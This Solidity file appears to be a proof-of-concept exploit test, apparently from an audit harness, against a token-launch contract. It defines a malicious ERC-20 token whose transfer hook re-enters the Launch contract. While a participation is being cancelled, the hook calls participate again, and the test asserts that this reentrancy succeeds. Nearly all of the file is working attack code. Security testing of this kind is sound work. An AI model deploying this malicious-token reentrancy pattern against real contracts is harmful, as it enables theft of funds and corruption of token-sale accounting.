// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract MaliciousToken_441_L00_r3 {
    string public name = "Mal";
    string public symbol = "MAL";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    address public launch;
    bytes public reentryCalldata;
    bool public attackEnabled;
    bool public reentryAttempted;
    bool public reentrySucceeded;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function setLaunch(address _launch) external {
        launch = _launch;
    }

    function setReentry(bytes calldata data) external {
        reentryCalldata = data;
    }

    function setAttackEnabled(bool v) external {
        attackEnabled = v;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        if (a != type(uint256).max) {
            require(a >= amount, "allowance");
            allowance[from][msg.sender] = a - amount;
        }
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        emit Transfer(from, to, amount);

        if (attackEnabled && from == launch && !reentryAttempted) {
            reentryAttempted = true;
            (bool ok,) = launch.call(reentryCalldata);
            reentrySucceeded = ok;
        }
    }
}

contract Exploit_441_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        MaliciousToken_441_L00_r3 token = new MaliciousToken_441_L00_r3();
        token.setLaunch(address(launch));

        _attacker(address(token));
        _protocol(address(launch));
        _measureToken(address(token));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _createMalGroup(address(token));

        token.mint(address(token), 2000e18);
        vm.prank(address(token));
        token.approve(address(launch), type(uint256).max);

        ParticipationRequest memory req1 = _makeParticipationRequest(
            bytes32("p1"), bytes32("u1"), address(token), 1000e18, address(token)
        );
        bytes memory sig1 = _signRequest(abi.encode(req1));
        vm.prank(address(token));
        launch.participate(req1, sig1);

        ParticipationRequest memory req2 = _makeParticipationRequest(
            bytes32("p2"), bytes32("u1"), address(token), 1000e18, address(token)
        );
        bytes memory sig2 = _signRequest(abi.encode(req2));
        token.setReentry(abi.encodeWithSelector(Launch.participate.selector, req2, sig2));

        CancelParticipationRequest memory cancelReq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: bytes32("p1"),
            userId: bytes32("u1"),
            userAddress: address(token),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sigCancel = _signRequest(abi.encode(cancelReq));
        token.setAttackEnabled(true);
        vm.prank(address(token));
        launch.cancelParticipation(cancelReq, sigCancel);

        assertTrue(token.reentrySucceeded(), "reentrancy did not succeed");
    }

    function _createMalGroup(address currency) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(testLaunchGroupId, currency, cfg, settings);
    }

    function _makeParticipationRequest(
        bytes32 participationId,
        bytes32 userId,
        address userAddress,
        uint256 tokenAmount,
        address currency
    ) private view returns (ParticipationRequest memory) {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: userAddress,
            tokenAmount: tokenAmount,
            currency: currency,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
